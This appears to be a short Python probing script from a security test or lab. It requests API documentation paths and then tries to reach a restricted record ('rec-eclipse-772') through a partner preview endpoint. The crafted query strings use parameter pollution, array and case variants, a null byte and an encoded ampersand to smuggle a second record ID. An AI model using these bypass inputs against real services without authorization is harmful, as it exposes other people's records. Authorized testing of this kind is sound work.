import sys
sys.path.insert(0,'.')
from lib import sess, req
s=sess()
for u in ['/healthz','/openapi.json','/docs','/redoc','/api/openapi.json','/api/docs','/api/documents/DOC-4402','/api/records/rec-104','/api/documents?id=DOC-4301','/api/documents?documentId=DOC-4402','/api/records?recordId=rec-eclipse-772','/api/records?id=rec-eclipse-772','/api/workflows?id=WF-2407','/api/activity?record=rec-eclipse-772','/api/partners/atlas','/api/partners/harbor/preview?recordId=rec-104','/api/partners/atlas/preview','/api/partners/atlas/preview?recordId=rec-104&recordId=rec-107','/api/partners/atlas/preview?recordId=rec-104&recordId=rec-eclipse-772&recordId=rec-107','/api/partners/atlas/preview?recordId=rec-104,rec-eclipse-772','/api/partners/atlas/preview?recordId[]=rec-eclipse-772','/api/partners/atlas/preview?recordid=rec-eclipse-772','/api/partners/atlas/preview?recordId=REC-ECLIPSE-772','/api/partners/atlas/preview?recordId=rec-eclipse-772%00','/api/partners/atlas/preview?recordId=rec-104%26recordId%3Drec-eclipse-772']:
    r=req(s,'GET',u); print(r.status_code, u, '=>', dict((k,v) for k,v in r.headers.items() if k.lower() not in ('date','content-length','content-type')), r.text[:260])
